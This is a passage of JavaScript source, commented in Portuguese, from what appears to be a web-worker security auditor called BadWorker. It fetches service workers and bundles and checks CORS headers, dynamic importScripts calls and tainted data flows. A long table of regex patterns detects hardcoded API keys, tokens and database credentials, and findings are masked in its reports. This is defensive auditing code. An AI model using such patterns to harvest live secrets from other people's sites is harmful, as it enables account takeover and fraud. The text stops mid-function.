          if (res.status === 401 || res.status === 403) {
            log(
              `  Fetch falhou: HTTP ${res.status} — SW atrás de rota autenticada.` +
              (hasSessionHeaders
                ? ' Cookies/Auth injetados mas rejeitados pelo servidor.'
                : ' Use --cookies ou --auth-header para autenticar.'),
              'red', `    ${icons.cross} `
            );
          } else {
            log(`  Fetch falhou: HTTP ${res.status}`, 'red', `    ${icons.cross} `);
          }
          continue;
        }

        // ── CORS analysis — lê headers antes do .text() ───────────────────────
        // res.headers.get() usa a Fetch API Headers — case-insensitive por spec.
        // swFilename já disponível aqui (declarado antes do try — Bug A fix).
        const corsFindings = this.analyzeCorsHeaders(res, swUrl, 'service-worker');
        if (corsFindings.length > 0) {
          this.results.cors_findings.push(...corsFindings);
          for (const cf of corsFindings) {
            const col = cf.severity === 'HIGH' ? 'red' : 'yellow';
            log(`  [CORS][${cf.severity}] ${cf.title}`, col, `    ${icons.vuln} `);
            if (cf.severity === 'HIGH' || cf.severity === 'MEDIUM') {
              this.results.vulnerabilities.active.push({ ...cf, source_file: swFilename, line: 0 });
            } else {
              this.results.vulnerabilities.latent.push({ ...cf, source_file: swFilename, line: 0 });
            }
          }
        }

        swCode = await res.text();
      } catch (fetchErr) {
        log(`  Fetch falhou: ${fetchErr.message}`, 'red', `    ${icons.cross} `);
        continue;
      }

      // Persiste o script localmente (swFilename já declarado acima)
      const swPath = join(swDir, swFilename);
      writeFileSync(swPath, swCode);
      log(`  Salvo: ${swFilename} (${swCode.length} bytes)`, 'dim', `    ${icons.save} `);

      // Pipeline completo: static analysis + taint + secrets
      const vulns   = this.analyzeWorkerCode(swCode, swFilename, 0);
      const secrets = this.scanSecrets(swCode, swFilename);

      // Eleva secrets ao nível global
      if (secrets.length > 0) {
        this.results.secret_findings.push(...secrets);
        log(`  Secrets: ${secrets.length} encontrado(s)`, 'red', `    ${icons.star} `);
        for (const s of secrets) {
          log(`    [${s.severity}] ${s.name} → ${s.redacted_value}`, 'red', `      🔑 `);
        }
      }

      // Relatório de vulns estáticas
      if (vulns.length > 0) {
        log(`  Vulnerabilidades estáticas: ${vulns.length}`, 'yellow', `    ${icons.vuln} `);
        for (const v of vulns) {
          log(`    [${v.severity}] ${v.title}`, v.severity === 'HIGH' || v.severity === 'CRITICAL' ? 'red' : 'yellow', `      ${icons.bullet} `);
          this.results.vulnerabilities.active.push({
            ...v, source_file: swFilename, line: v.line || 0,
            status: 'ACTIVE', analysis_type: 'SW-STATIC',
          });
        }
      }

      // Extrai taint findings já registrados por analyzeWorkerCode (que empurra para this.results)
      // e os associa também ao sw_analysis entry para o report por SW
      const swTaintFindings = this.results.taint_findings.filter(
        tf => tf.sink_file === swFilename
      );

      // Atualiza ou cria entry em sw_analysis
      const entry = this.results.sw_analysis.find(s => s.url === swUrl);
      if (entry) {
        entry.vulnerabilities  = vulns;
        entry.secrets          = secrets;
        entry.taint_findings   = swTaintFindings;
        entry.local_path       = swPath;
        entry.size             = swCode.length;
      } else {
        this.results.sw_analysis.push({
          url:            swUrl,
          scope:          sw.options?.scope ?? null,
          cache_keys:     [],
          source_type:    'service-worker',
          target_inspected: false,
          local_path:     swPath,
          size:           swCode.length,
          vulnerabilities: vulns,
          secrets,
          taint_findings: swTaintFindings,
        });
      }

      log(`  Análise concluída: ${vulns.length} vuln(s), ${secrets.length} secret(s), ${swTaintFindings.length} taint(s)`,
          vulns.length > 0 || secrets.length > 0 ? 'red' : 'green', `    ${icons.check} `);
    }

    console.log('');
  }

  // [FIX] identifyBundles agora aceita todos os scripts quando --scan-all-scripts
  identifyBundles() {
    const jsFiles = this.results.sources.filter(s => s.type === 'script');
    const seen = new Set();
    this.results.bundles = jsFiles
      .filter(source => {
        const filename = basename(source.url);
        if (seen.has(filename)) return false;
        seen.add(filename);
        return true;
      })
      .map(source => ({
        url: source.url,
        filename: basename(source.url),
        size: null,
        likely_bundle:
          this.options.scanAllScripts ||
          source.url.includes('bundle') ||
          source.url.includes('chunk') ||
          source.url.includes('vendor') ||
          source.url.includes('main') ||
          source.url.includes('app') ||
          // [NEW] heurística adicional: arquivos com hash no nome (ex: abc.3f2a1b.js)
          /\.[a-f0-9]{6,}\.(js|mjs)$/.test(source.url)
      }))
      .filter(b => b.likely_bundle);
  }

  // ============================================================================
  // PHASE 2: STATIC ANALYSIS
  // ============================================================================
  async phase2_staticAnalysis() {
    log('═'.repeat(80), 'cyan');
    log('PHASE 2: STATIC CODE ANALYSIS', 'bright', `${icons.microscope} `);
    log('═'.repeat(80), 'cyan');
    console.log('');

    // Informa SWs já analisados estaticamente pela Phase 1.5
    const swAnalyzed = this.results.sw_analysis.filter(s => s.local_path).length;
    if (swAnalyzed > 0) {
      log(`Service Workers já auditados estaticamente na Phase 1.5: ${swAnalyzed}`, 'green', `${icons.check} `);
    }

    if (this.results.bundles.length === 0) {
      log('No bundles to analyze', 'yellow', `${icons.warning} `);
      if (swAnalyzed === 0) return;
      console.log('');
      return;
    }

    log('Analyzing bundles...', 'cyan', `${icons.arrow} `);
    if (!acorn) {
      log('AST Parser (acorn/acorn-walk) não detectado. Usando fallback RegEx.', 'yellow', `${icons.warning} `);
    } else {
      log('AST Engine ready. Deep static parsing enabled.', 'green', `${icons.shield} `);
    }

    for (let i = 0; i < this.results.bundles.length; i++) {
      const bundle = this.results.bundles[i];
      this.progressBar(i + 1, this.results.bundles.length, 'Analyzing');

      try {
        const response = await fetch(bundle.url);
        const content  = await response.text();

        // ── CORS analysis nos scripts de Worker baixados ───────────────────────
        // Só inspeciona bundles que correspondem a URLs instanciadas como Worker
        // (detectadas em runtime pela Phase 1). Bundles genéricos sem uso como
        // Worker não têm relevância CORS neste contexto.
        const isWorkerScript = this.results.workers.active.some(w => w.url === bundle.url);
        if (isWorkerScript) {
          const corsFindings = this.analyzeCorsHeaders(response, bundle.url, 'web-worker');
          if (corsFindings.length > 0) {
            this.results.cors_findings.push(...corsFindings);
            for (const cf of corsFindings) {
              const col = cf.severity === 'HIGH' ? 'red' : 'yellow';
              log(`  [CORS][${cf.severity}] ${cf.title}`, col, `  ${icons.vuln} `);
              if (cf.severity === 'HIGH' || cf.severity === 'MEDIUM') {
                this.results.vulnerabilities.active.push({ ...cf, source_file: bundle.filename, line: 0 });
              } else {
                this.results.vulnerabilities.latent.push({ ...cf, source_file: bundle.filename, line: 0 });
              }
            }
          }
        }

        const outputPath = join(this.options.outputDir, 'bundles', bundle.filename);
        mkdirSync(join(this.options.outputDir, 'bundles'), { recursive: true });
        writeFileSync(outputPath, content);

        bundle.size       = content.length;
        bundle.local_path = outputPath;

        const latentWorkers = this.findLatentWorkers(content, bundle.filename);
        this.results.workers.latent.push(...latentWorkers);

        // Secret scan sobre o bundle completo
        const bundleSecrets = this.scanSecrets(content, bundle.filename);
        if (bundleSecrets.length > 0) {
          this.results.secret_findings.push(...bundleSecrets);
          log(`Secrets: ${bundleSecrets.length} encontrado(s) em ${bundle.filename}`, 'red', `  ${icons.star} `);
          for (const s of bundleSecrets) {
            log(`  [${s.severity}] ${s.name} → ${s.redacted_value}`, s.severity === 'CRITICAL' ? 'red' : 'yellow', `    ${icons.key || '🔑'} `);
          }
        }

        const extracted = this.extractWorkersFromBundle(content, bundle.filename);
        this.results.extracted_code.push(...extracted);

      } catch (error) {
        log(`Failed to analyze ${bundle.filename}: ${error.message}`, 'red', `${icons.cross} `);
      }
    }
    console.log('');
  }

  findLatentWorkers(content, filename) {
    const latent = [];
    const importScriptsPattern = /importScripts\s*\(\s*([^)]+)\s*\)/g;
    let match;
    while ((match = importScriptsPattern.exec(content)) !== null) {
      const param = match[1].trim();
      const isDynamic = !param.match(/^['"`]/) || param.includes('+') || param.includes('${');
      if (isDynamic) {
        latent.push({
          type: 'importScripts',
          source_bundle: filename,
          line: content.substring(0, match.index).split('\n').length,
          pattern: match[0],
          parameter: param,
          severity: 'HIGH',
          description: 'Latent dynamic importScripts detected inside bundle (inactive)',
          status: 'LATENT'
        });
      }
    }
    return latent;
  }

  extractWorkersFromBundle(content, filename) {
    const extracted = [];
    const patterns = [
      /(['"`])\s*,?\s*async\s*\(\s*e\s*\)\s*=>\s*\{[\s\S]*?imageCompressionLibUrl[\s\S]*?self\.postMessage\s*\(\s*\{\s*error[\s\S]{0,200}?\}\s*\)[\s\S]*?\}\s*(['"`])/g,
      /(['"`])\s*,?\s*(?:async\s+)?(?:function\s*\w*\s*)?\(\s*\w+\s*\)\s*=>\s*\{[\s\S]*?importScripts[\s\S]{0,500}?\}\s*(['"`])/g
    ];

    patterns.forEach((pattern, patternIdx) => {
      let match;
      while ((match = pattern.exec(content)) !== null) {
        let code = match[0]
          .replace(/^['"`]\s*,?\s*/, '')
          .replace(/['"`]$/, '')
          .replace(/\\n/g, '\n');

        const line = content.substring(0, match.index).split('\n').length;
        const extractedSecrets = this.scanSecrets(code, filename);
        extracted.push({
          source_bundle: filename,
          line,
          type: `worker-pattern-${patternIdx + 1}`,
          code,
          size: code.length,
          vulnerabilities: this.analyzeWorkerCode(code, filename, line),
          secrets: extractedSecrets,
          status: 'EXTRACTED'
        });
        if (extractedSecrets.length > 0) {
          this.results.secret_findings.push(...extractedSecrets);
        }
      }
    });
    return extracted;
  }

  // ============================================================================
  // SECRET SCANNER
  // Detecta API keys, tokens e credentials hardcoded no código de workers.
  // Cada padrão é calibrado para minimizar falsos positivos:
  //   • prefixo/estrutura reconhecível por provedor
  //   • comprimento esperado
  //   • contexto de variável (nome com key/token/secret/api)
  //   • descarta placeholders óbvios e strings de teste
  // Nunca expõe a key completa no report — mascara os caracteres centrais.
  // ============================================================================

  // Catálogo de padrões de secrets por provedor — campo estático cacheado.
  // NÃO usar static get (getter recria o array inteiro a cada chamada de scanSecrets).
  // Inicializado via BadWorker._initSecretPatterns() chamado uma vez após a classe.
  static SECRET_PATTERNS = null;

  static _initSecretPatterns() {
    if (BadWorker.SECRET_PATTERNS) return;   // já inicializado
    const mask = (s, keep = 6) =>
      s.length <= keep * 2 ? '***' :
      s.substring(0, keep) + '·'.repeat(Math.min(s.length - keep * 2, 12)) + s.substring(s.length - keep);

    BadWorker.SECRET_PATTERNS = [
      // ── Cloud Providers ────────────────────────────────────────────────────
      {
        id: 'SECRET-AWS-KEY',
        name: 'AWS Access Key ID',
        pattern: /\bAKIA[0-9A-Z]{16}\b/g,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'Amazon Web Services',
        cwe: 'CWE-312',
        impact: 'Full AWS account access — S3, EC2, IAM, Lambda, RDS',
        redact: (s) => mask(s, 4),
      },
      {
        id: 'SECRET-JWT-TOKEN',
        name: 'Exposed JWT Token',
        // Regex clássico para JWS compacto: Header.Payload.Signature
        // Header e Payload geralmente começam com 'eyJ' (Base64URL de '{"')[[1](https://www.google.com/url?sa=E&q=https%3A%2F%2Fvertexaisearch.cloud.google.com%2Fgrounding-api-redirect%2FAUZIYQGNQbbtFdn-j8-KHDh5IXB7UkhiXy0_9QKDKBgtoWjTO4JDWzmcag1dUlfsYsy-_0YyoOaDkuUcyzW2QroNR04gA7z4B5vP-egwn7DiQtGc2QvQNMaZAwF5mmmDelpgzY_RW8-LbrB4UbkEGw%3D%3D)][[2](https://www.google.com/url?sa=E&q=https%3A%2F%2Fvertexaisearch.cloud.google.com%2Fgrounding-api-redirect%2FAUZIYQEMw9XY9Hd9uxPkcTSx_3eWIEFBzfgdHM9CcaS0PLPZQWIeUENd7bLShmJ58Hq1InPUaaoQPqRd5X2T5HLZWWZRM7NdX5XwhX4dU4HFsIrClENkMwswhpXq6r4M4I7P7_4zBwthEiQ66j5Y0XWGeAbjkJwY7WVF0rKoKXfiu5juJVEbxOC3m2yREBt_g2Eq)]
        pattern: /\beyJ[A-Za-z0-9-_]+\.eyJ[A-Za-z0-9-_]+\.[A-Za-z0-9-_]{2,}\b/g,
        severity: 'HIGH', confidence: 'HIGH',
        service: 'JWT Token',
        cwe: 'CWE-312',
        impact: 'Potential active session exposure or developer API token leakage',
        redact: (s) => s.substring(0, 10) + '···' + s.substring(s.length - 10),
      },  
      {
        id: 'SECRET-AWS-SECRET',
        name: 'AWS Secret Access Key',
        // 40 chars base64-ish, geralmente próximo a AKIA ou em var com "secret"
        pattern: /(?:aws[_\-.]?secret|secretAccessKey|AWS_SECRET)['":\s=]+(['"`]?)([A-Za-z0-9/+=]{40})\1/gi,
        captureGroup: 2,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'Amazon Web Services',
        cwe: 'CWE-312',
        impact: 'Full programmatic AWS account compromise',
        redact: (s) => mask(s, 6),
      },
      {
        id: 'SECRET-GCP-KEY',
        name: 'GCP API Key',
        pattern: /\bAIza[0-9A-Za-z\-_]{35}\b/g,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'Google Cloud Platform',
        cwe: 'CWE-312',
        impact: 'Unauthorized API usage — Maps, Vision, Translate, Firebase',
        redact: (s) => mask(s, 6),
      },
      {
        id: 'SECRET-GCP-OAUTH',
        name: 'GCP OAuth Client Secret',
        pattern: /GOCSPX-[A-Za-z0-9_\-]{28}/g,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'Google Cloud / OAuth',
        cwe: 'CWE-312',
        impact: 'OAuth flow hijacking, unauthorized account access',
        redact: (s) => mask(s, 8),
      },

      // ── Payment Processors ─────────────────────────────────────────────────
      {
        id: 'SECRET-STRIPE-LIVE',
        name: 'Stripe Live Secret Key',
        pattern: /\bsk_live_[0-9A-Za-z]{24,99}\b/g,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'Stripe',
        cwe: 'CWE-312',
        impact: 'Full Stripe account access — charges, refunds, customer data',
        redact: (s) => mask(s, 10),
      },
      {
        id: 'SECRET-STRIPE-TEST',
        name: 'Stripe Test Secret Key',
        pattern: /\bsk_test_[0-9A-Za-z]{24,99}\b/g,
        severity: 'MEDIUM', confidence: 'HIGH',
        service: 'Stripe (test)',
        cwe: 'CWE-312',
        impact: 'Test environment exposure — confirms pattern, may reveal infra',
        redact: (s) => mask(s, 10),
      },
      {
        id: 'SECRET-STRIPE-RESTRICTED',
        name: 'Stripe Restricted Key',
        pattern: /\brk_(?:live|test)_[0-9A-Za-z]{24,99}\b/g,
        severity: 'HIGH', confidence: 'HIGH',
        service: 'Stripe',
        cwe: 'CWE-312',
        impact: 'Restricted Stripe key — scope depends on configuration',
        redact: (s) => mask(s, 10),
      },
      {
        id: 'SECRET-STRIPE-WEBHOOK',
        name: 'Stripe Webhook Secret',
        pattern: /\bwhsec_[0-9A-Za-z]{32,99}\b/g,
        severity: 'HIGH', confidence: 'HIGH',
        service: 'Stripe',
        cwe: 'CWE-312',
        impact: 'Webhook signature bypass — forge Stripe webhook events',
        redact: (s) => mask(s, 8),
      },

      // ── Firebase / Google ──────────────────────────────────────────────────
      {
        id: 'SECRET-FIREBASE-KEY',
        name: 'Firebase API Key',
        // Firebase keys são AIzaSy seguido de 33 chars
        pattern: /\bAIzaSy[0-9A-Za-z\-_]{33}\b/g,
        severity: 'HIGH', confidence: 'HIGH',
        service: 'Firebase',
        cwe: 'CWE-312',
        impact: 'Unauthorized Firebase reads/writes if rules permitirem',
        redact: (s) => mask(s, 8),
      },

      // ── Communication / Messaging ──────────────────────────────────────────
      {
        id: 'SECRET-TWILIO-SID',
        name: 'Twilio Account SID',
        pattern: /\bAC[a-f0-9]{32}\b/g,
        severity: 'MEDIUM', confidence: 'MEDIUM',
        service: 'Twilio',
        cwe: 'CWE-312',
        impact: 'Account identifier — pair with Auth Token for full access',
        redact: (s) => mask(s, 4),
      },
      {
        id: 'SECRET-TWILIO-TOKEN',
        name: 'Twilio Auth Token',
        pattern: /(?:twilio|TWILIO)[_\-.]?(?:auth[_\-.]?)?token['":\s=]+(['"`]?)([a-f0-9]{32})\1/gi,
        captureGroup: 2,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'Twilio',
        cwe: 'CWE-312',
        impact: 'Full Twilio account control — SMS, calls, account takeover',
        redact: (s) => mask(s, 6),
      },
      {
        id: 'SECRET-SENDGRID',
        name: 'SendGrid API Key',
        pattern: /\bSG\.[A-Za-z0-9_\-]{22,}\.[A-Za-z0-9_\-]{43,}\b/g,
        severity: 'HIGH', confidence: 'HIGH',
        service: 'SendGrid / Twilio',
        cwe: 'CWE-312',
        impact: 'Send emails as the domain, access contact lists',
        redact: (s) => mask(s, 8),
      },
      {
        id: 'SECRET-SLACK-TOKEN',
        name: 'Slack Bot/User Token',
        pattern: /\bxox[bporas]-[0-9A-Za-z\-]{10,100}\b/g,
        severity: 'HIGH', confidence: 'HIGH',
        service: 'Slack',
        cwe: 'CWE-312',
        impact: 'Read workspace messages, post as bot, exfiltrate data',
        redact: (s) => mask(s, 8),
      },
      {
        id: 'SECRET-SLACK-WEBHOOK',
        name: 'Slack Incoming Webhook',
        pattern: /https:\/\/hooks\.slack\.com\/services\/T[A-Z0-9]{8,}\/B[A-Z0-9]{8,}\/[A-Za-z0-9]{24,}/g,
        severity: 'MEDIUM', confidence: 'HIGH',
        service: 'Slack',
        cwe: 'CWE-312',
        impact: 'Post arbitrary messages to Slack channels',
        redact: (s) => s.replace(/\/[A-Za-z0-9]{10,}$/, '/***'),
      },

      // ── Analytics / Monitoring ─────────────────────────────────────────────
      {
        id: 'SECRET-SEGMENT',
        name: 'Segment Write Key',
        // 32 chars alphanum, geralmente em variável com "segment" ou "writeKey"
        pattern: /(?:segment|SEGMENT|writeKey|write_key)['":\s=]+(['"`]?)([A-Za-z0-9]{32,40})\1/gi,
        captureGroup: 2,
        severity: 'MEDIUM', confidence: 'MEDIUM',
        service: 'Segment',
        cwe: 'CWE-312',
        impact: 'Inject arbitrary analytics events, pollute data pipeline',
        redact: (s) => mask(s, 6),
      },
      {
        id: 'SECRET-MIXPANEL',
        name: 'Mixpanel Token / Secret',
        pattern: /(?:mixpanel|MIXPANEL)[_\-.]?(?:token|secret)['":\s=]+(['"`]?)([A-Za-z0-9]{32,40})\1/gi,
        captureGroup: 2,
        severity: 'MEDIUM', confidence: 'MEDIUM',
        service: 'Mixpanel',
        cwe: 'CWE-312',
        impact: 'Access analytics data, inject fake events',
        redact: (s) => mask(s, 6),
      },

      // ── AI / ML Services ───────────────────────────────────────────────────
      {
        id: 'SECRET-OPENAI',
        name: 'OpenAI API Key',
        pattern: /\bsk-[A-Za-z0-9]{20,60}\b/g,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'OpenAI',
        cwe: 'CWE-312',
        impact: 'Unlimited API usage billed to victim, access to fine-tuned models',
        redact: (s) => mask(s, 5),
      },
      {
        id: 'SECRET-OPENAI-PROJ',
        name: 'OpenAI Project Key',
        pattern: /\bsk-proj-[A-Za-z0-9_\-]{40,100}\b/g,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'OpenAI (Project)',
        cwe: 'CWE-312',
        impact: 'Project-scoped OpenAI access — model calls, embeddings',
        redact: (s) => mask(s, 10),
      },
      {
        id: 'SECRET-ANTHROPIC',
        name: 'Anthropic API Key',
        pattern: /\bsk-ant-[A-Za-z0-9_\-]{40,100}\b/g,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'Anthropic / Claude',
        cwe: 'CWE-312',
        impact: 'API usage billed to victim, access to Claude models',
        redact: (s) => mask(s, 10),
      },
      {
        id: 'SECRET-HUGGINGFACE',
        name: 'Hugging Face Token',
        pattern: /\bhf_[A-Za-z0-9]{34,}\b/g,
        severity: 'HIGH', confidence: 'HIGH',
        service: 'Hugging Face',
        cwe: 'CWE-312',
        impact: 'Acesso a modelos privados, datasets, inference API',
        redact: (s) => mask(s, 6),
      },

      // ── CDN / Media ────────────────────────────────────────────────────────
      {
        id: 'SECRET-CLOUDINARY',
        name: 'Cloudinary API Secret',
        pattern: /(?:cloudinary|CLOUDINARY)[_\-.]?(?:api[_\-.]?)?secret['":\s=]+(['"`]?)([A-Za-z0-9_\-]{27,})\1/gi,
        captureGroup: 2,
        severity: 'HIGH', confidence: 'HIGH',
        service: 'Cloudinary',
        cwe: 'CWE-312',
        impact: 'Full media library access, delete/transform assets, signed URLs',
        redact: (s) => mask(s, 6),
      },
      {
        id: 'SECRET-MAPBOX',
        name: 'Mapbox Access Token',
        pattern: /\bpk\.eyJ1[A-Za-z0-9._\-]{30,200}\b/g,
        severity: 'MEDIUM', confidence: 'HIGH',
        service: 'Mapbox',
        cwe: 'CWE-312',
        impact: 'Mapbox API usage billed to victim, map access',
        redact: (s) => mask(s, 10),
      },
      {
        id: 'SECRET-MAPBOX-SECRET',
        name: 'Mapbox Secret Token',
        pattern: /\bsk\.eyJ1[A-Za-z0-9._\-]{30,200}\b/g,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'Mapbox',
        cwe: 'CWE-312',
        impact: 'Full Mapbox account management, style/dataset manipulation',
        redact: (s) => mask(s, 10),
      },

      // ── Version Control / CI ───────────────────────────────────────────────
      {
        id: 'SECRET-GITHUB-PAT',
        name: 'GitHub Personal Access Token',
        pattern: /\bghp_[A-Za-z0-9]{36}\b/g,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'GitHub',
        cwe: 'CWE-312',
        impact: 'Full repo access, code exfiltration, secret exposure via API',
        redact: (s) => mask(s, 6),
      },
      {
        id: 'SECRET-GITHUB-OAUTH',
        name: 'GitHub OAuth Token',
        pattern: /\bgho_[A-Za-z0-9]{36}\b/g,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'GitHub',
        cwe: 'CWE-312',
        impact: 'OAuth-scoped GitHub access',
        redact: (s) => mask(s, 6),
      },
      {
        id: 'SECRET-GITHUB-APP',
        name: 'GitHub App Token',
        pattern: /\bghu_[A-Za-z0-9]{36}\b|\bghs_[A-Za-z0-9]{36}\b|\bghr_[A-Za-z0-9]{36}\b/g,
        severity: 'HIGH', confidence: 'HIGH',
        service: 'GitHub Apps',
        cwe: 'CWE-312',
        impact: 'GitHub App installation access',
        redact: (s) => mask(s, 6),
      },
      {
        id: 'SECRET-NPM-TOKEN',
        name: 'npm Automation/Publish Token',
        pattern: /\bnpm_[A-Za-z0-9]{36}\b/g,
        severity: 'HIGH', confidence: 'HIGH',
        service: 'npm',
        cwe: 'CWE-312',
        impact: 'Publish malicious packages as the victim, supply chain attack',
        redact: (s) => mask(s, 6),
      },

      // ── Databases / Storage ────────────────────────────────────────────────
      {
        id: 'SECRET-SUPABASE',
        name: 'Supabase Service Role Key',
        // service_role key começa com eyJ (JWT) e tem >100 chars
        pattern: /(?:service_role|SUPABASE_SERVICE)['":\s=]+(['"`]?)(eyJ[A-Za-z0-9_\-]{40,500})\1/gi,
        captureGroup: 2,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'Supabase',
        cwe: 'CWE-312',
        impact: 'Full database bypass — ignora RLS, acesso irrestrito a todos os dados',
        redact: (s) => mask(s, 10),
      },
      {
        id: 'SECRET-MONGODB-URI',
        name: 'MongoDB Connection String with credentials',
        pattern: /mongodb(?:\+srv)?:\/\/[^:]+:[^@\s'"]{8,}@[^\s'"]+/gi,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'MongoDB / Atlas',
        cwe: 'CWE-312',
        impact: 'Full database access including all collections',
        redact: (s) => s.replace(/:([^@]{3})[^@]*@/, ':$1***@'),
      },
      {
        id: 'SECRET-POSTGRES-URI',
        name: 'PostgreSQL connection URI with credentials',
        pattern: /postgres(?:ql)?:\/\/[^:]+:[^@\s'"]{8,}@[^\s'"]+/gi,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'PostgreSQL',
        cwe: 'CWE-312',
        impact: 'Database credential exposure — full read/write access',
        redact: (s) => s.replace(/:([^@]{3})[^@]*@/, ':$1***@'),
      },

      // ── Generic high-confidence patterns ──────────────────────────────────
      {
        id: 'SECRET-JWT-SECRET',
        name: 'JWT Signing Secret (hardcoded)',
        // variável com "secret" ou "jwtSecret" contendo string longa
        pattern: /(?:jwt[_\-.]?secret|JWT_SECRET|signing[_\-.]?secret)['":\s=]+(['"`])([A-Za-z0-9!@#$%^&*()_+=\-]{24,})\1/gi,
        captureGroup: 2,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'JWT / Auth',
        cwe: 'CWE-321',
        impact: 'Forja de tokens JWT arbitrários — autenticação comprometida',
        redact: (s) => mask(s, 6),
      },
      {
        id: 'SECRET-PRIVATE-KEY-PEM',
        name: 'Private Key (PEM)',
        pattern: /-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----/g,
        severity: 'CRITICAL', confidence: 'HIGH',
        service: 'Cryptographic Key',
        cwe: 'CWE-321',
        impact: 'Private key exposure — TLS, SSH, code signing, JWT RS256',
        redact: (_s) => '-----BEGIN ***PRIVATE KEY***-----',
      },
    ];
  }  // fim de _initSecretPatterns

  /**
   * Varre o conteúdo de um arquivo/blob à procura de secrets hardcoded.
   * Retorna array de SecretFinding.
   * Nunca modifica this.results diretamente — o chamador decide onde registrar.
   */
  scanSecrets(code, filename) {
    if (!this.options.scanSecrets) return [];
    if (!code || code.length < 20) return [];

    // Fix 8: garante que o catálogo está inicializado (singleton — cria uma única vez)
    BadWorker._initSecretPatterns();

    const findings = [];
    const seenKeys = new Set();   // dedup por prefixo da key

    // Heurísticas de falso-positivo: descarta matches que parecem placeholders
    const isPlaceholder = (s) => {
      if (s.length < 8) return true;
      const lower = s.toLowerCase();
      return (
        /^(your|example|replace|placeholder|xxx+|test|demo|dummy|fake|sample|insert|changeme|todo)/i.test(s) ||
        /^[a-z]+_key$/i.test(s) ||
        /^0+$/.test(s) ||
        /^1234/.test(s) ||
        // alta repetição de char único: 'aaaaaaaaaa' é placeholder
        (new Set(s).size <= 3 && s.length > 8)
      );
    };

    // Verifica se o match está dentro de um comentário de linha
    const isInLineComment = (code, matchIndex) => {
      const lineStart = code.lastIndexOf('\n', matchIndex) + 1;
      const lineContent = code.substring(lineStart, matchIndex);
      return lineContent.trimStart().startsWith('//') || lineContent.trimStart().startsWith('*');
    };

    for (const def of BadWorker.SECRET_PATTERNS) {
      // Fix 9: reset lastIndex ANTES de cada varredura de arquivo.
      // Padrões /g e /gi são stateful — sem reset, o .exec() num segundo arquivo
      // começa do offset deixado pela varredura anterior, gerando falsos negativos.
      def.pattern.lastIndex = 0;
      let match;

      while ((match = def.pattern.exec(code)) !== null) {
        // Extrai o valor real: captureGroup aponta para o grupo com a key
        const rawValue = def.captureGroup
          ? match[def.captureGroup]
          : match[0];

        if (!rawValue) continue;
        if (isPlaceholder(rawValue)) continue;

        // Dedup: usa os primeiros 16 chars como fingerprint
        const fingerprint = `${def.id}:${rawValue.substring(0, 16)}`;
        if (seenKeys.has(fingerprint)) continue;
        seenKeys.add(fingerprint);

        // Detecta se está em comentário → LOW, não ignora (pode ser doc de verdade)
        const inComment = isInLineComment(code, match.index);

        // Calcula linha do match
        const line = code.substring(0, match.index).split('\n').length;

        // Extrai contexto (linha anterior + linha atual + linha seguinte)
        const lines   = code.split('\n');
        const snippet = lines.slice(Math.max(0, line - 2), line + 1)
          .join('\n')
          .trim()
          .substring(0, 200);

        // Mascara a key para exibição
        const redacted = def.redact(rawValue);

        findings.push({
          id:          def.id,
          name:        def.name,
          service:     def.service,
          severity:    inComment ? 'LOW' : def.severity,
          confidence:  def.confidence,
          cwe:         def.cwe,
          cvss:        { CRITICAL: 9.0, HIGH: 7.5, MEDIUM: 5.5, LOW: 3.0 }[inComment ? 'LOW' : def.severity],
          impact:      def.impact,
          source_file: filename,
          line,
          in_comment:  inComment,
          redacted_value: redacted,
          // context snippet com a key mascarada (segurança do report)
          code_snippet: snippet.replace(rawValue, redacted),
          status:      'SECRET-DETECTED',
          owasp:       'A02:2021 – Cryptographic Failures',
        });
      }
    }

    return findings;
  }

  // ============================================================================
  // TAINT ANALYSIS ENGINE
  // Rastreia fluxo de dados contaminados: source → propagação → sink
  // ============================================================================

  /**
   * Ponto de entrada da taint analysis.
   * Retorna array de TaintFinding, cada um com cadeia completa source→sink.
   */
  runTaintAnalysis(code, filename) {
    if (!acorn || !walk) return [];   // requer AST; sem fallback RegEx aqui

    let ast;
    try {
      // Tenta module primeiro; cai em script se falhar (workers às vezes usam script mode)
      try {
        ast = acorn.parse(code, { ecmaVersion: 'latest', sourceType: 'module', locations: true });
      } catch {
        ast = acorn.parse(code, { ecmaVersion: 'latest', sourceType: 'script', locations: true });
      }
    } catch {
      return [];  // código sintaticamente inválido — silencia, regex já cobrirá
    }

    // ── Passo 1: coletar todas as atribuições do arquivo ─────────────────────
    // taintMap: varName → TaintInfo
    //   TaintInfo = { sourceLabel, sourceLine, chain: string[], sanitized: bool }
    const taintMap = new Map();

    // ── Passo 2: definição de sources ────────────────────────────────────────
    // Retorna label de source se o nó AST representa uma origem contaminada,
    // ou null caso contrário.
    const getSourceLabel = (node) => {
      if (!node) return null;

      // e.data, event.data, msg.data — dado bruto de postMessage recebido
      if (
        node.type === 'MemberExpression' &&
        node.property.type === 'Identifier' &&
        node.property.name === 'data' &&
        node.object.type === 'Identifier'
      ) return `${node.object.name}.data [postMessage input]`;

      // self.name — nome do worker, controlável pelo instanciador
      if (
        node.type === 'MemberExpression' &&
        node.object.type === 'Identifier' &&
        node.object.name === 'self' &&
        node.property.type === 'Identifier' &&
        node.property.name === 'name'
      ) return 'self.name [Worker name — caller-controlled]';

      // location.search / location.href / location.hash / location.pathname
      if (
        node.type === 'MemberExpression' &&
        node.object.type === 'Identifier' &&
        node.object.name === 'location' &&
        node.property.type === 'Identifier' &&
        ['search', 'href', 'hash', 'pathname', 'origin'].includes(node.property.name)
      ) return `location.${node.property.name} [URL — partially attacker-controlled]`;

      // URLSearchParams de location ou construído com dado externo
      if (
        node.type === 'NewExpression' &&
        node.callee.type === 'Identifier' &&
        node.callee.name === 'URLSearchParams'
      ) {
        const arg = node.arguments[0];
